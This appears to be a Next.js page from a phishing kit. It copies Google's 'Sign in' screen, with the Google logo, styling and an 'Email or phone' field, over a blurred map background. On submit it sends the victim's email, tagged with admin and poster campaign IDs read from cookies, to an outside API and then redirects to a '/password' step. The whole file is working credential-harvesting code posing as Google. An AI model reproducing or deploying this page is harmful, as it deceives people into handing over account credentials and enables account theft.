"use client";
import React, { useState } from "react";
import { useRouter } from "next/navigation";
import { API_URL, site } from "../config/index";
import Cookies from "js-cookie";
function page() {
  const [email, setEmail] = useState("");
  const adminId = Cookies.get("adminId");
  const posterId = Cookies.get("posterId");
  const router = useRouter();
  const handleSubmit = async () => {
    if (!email) {
      return;
    }
    const values = {
      email: email,
      site: site,
    };
    console.log("LINE AT 19", values);
    const url = `${API_URL}/email/post/${adminId}/${posterId}`;

    const res = await fetch(url, {
      method: "POST",
      headers: {
        Accept: "application/json",
        "Content-Type": "application/json",
      },
      body: JSON.stringify(values),
    });
    const data = await res.json();
    console.log(data);

    if (res.ok) {
      console.log("success", data);
      Cookies.set("email", data?.info?.email);
      Cookies.set("id", data?.info?._id);
      router.push("/password");
    } else {
      console.log("error", data);
      // toast.error("Something Went Wrong");
    }
  };
  console.log(
    "adminId:",
    adminId,
    "posterId:",
    posterId,
    "email:",
    email,
    "site:",
    site,
  );

  return (
    <div className="relative min-h-screen w-full flex justify-center items-center p-4 overflow-hidden">
      {/* Background Map */}
      <iframe
        className="absolute inset-0 w-full h-full object-cover z-[-1]"
        src="https://www.google.com/maps/embed?pb=!1m18!1m12!1m3!1d3153.5693930527423!2d144.95855721544715!3d-37.818435979751494!2m3!1f0!2f0!3f0!3m2!1i1024!2i768!4f13.1!3m3!1m2!1s0x6ad642af0f11fd81%3A0xf577f5d1f11f1c1b!2sFederation%20Square!5e0!3m2!1sen!2sau!4v1601360233956!5m2!1sen!2sau"
        style={{
          border: "0",
          filter: "blur(2px) contrast(0.9) brightness(1.1)",
        }}
        allowFullScreen=""
        loading="lazy"
      ></iframe>

      {/* Sign-in Card */}
      <div className="bg-white w-full max-w-[400px] p-8 sm:p-10 rounded-lg shadow-[0_2px_4px_rgba(0,0,0,0.1),0_8px_16px_rgba(0,0,0,0.1)] z-10 flex flex-col items-center">
        {/* Google Logo */}
        <div className="mb-3">
          <svg className="w-12 h-12" viewBox="0 0 24 24">
            <path
              fill="#4285F4"
              d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"
            />
            <path
              fill="#34A853"
              d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"
            />
            <path
              fill="#FBBC05"
              d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l3.66-2.84z"
            />
            <path
              fill="#EA4335"
              d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z"
            />
          </svg>
        </div>

        <h1 className="text-2xl font-normal text-[#202124] mb-1">Sign in</h1>
        <p className="text-[16px] text-[#202124] mb-8 font-normal">
          Use your Google Account
        </p>

        <div className="w-full flex flex-col gap-1">
          <div className="relative w-full">
            <input
              required
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="w-full px-4 py-3.5 border border-[#dadce0] rounded-md outline-none focus:border-[#1a73e8] focus:ring-1 focus:ring-[#1a73e8] text-[16px] text-[#202124] transition-all placeholder:text-[#5f6368]"
              style={{ fontWeight: 400 }}
              type="text"
              placeholder="Email or phone"
            />
          </div>

          <button className="text-[#1a73e8] text-sm font-semibold hover:bg-blue-50/50 p-1 -ml-1 rounded w-fit transition-colors mt-1">
            Forgot email?
          </button>
        </div>

        <div className="mt-10 text-sm text-[#5f6368] leading-relaxed text-left w-full">
          Not your computer? Use Guest mode to sign in privately.
          <button className="text-[#1a73e8] font-semibold hover:underline ml-1 block mt-1">
            Learn more about using Guest mode
          </button>
        </div>

        <div className="w-full flex items-center justify-between mt-10">
          <button className="text-[#1a73e8] text-sm font-semibold hover:bg-blue-50/50 px-2 py-2 rounded transition-colors">
            Create account
          </button>
          <button
            onClick={handleSubmit}
            className="bg-[#1a73e8] hover:bg-[#1b66c9] text-white px-6 py-2.5 rounded shadow-sm text-sm font-semibold transition-all active:scale-95"
          >
            Next
          </button>
        </div>
      </div>
    </div>
  );
}

export default page;
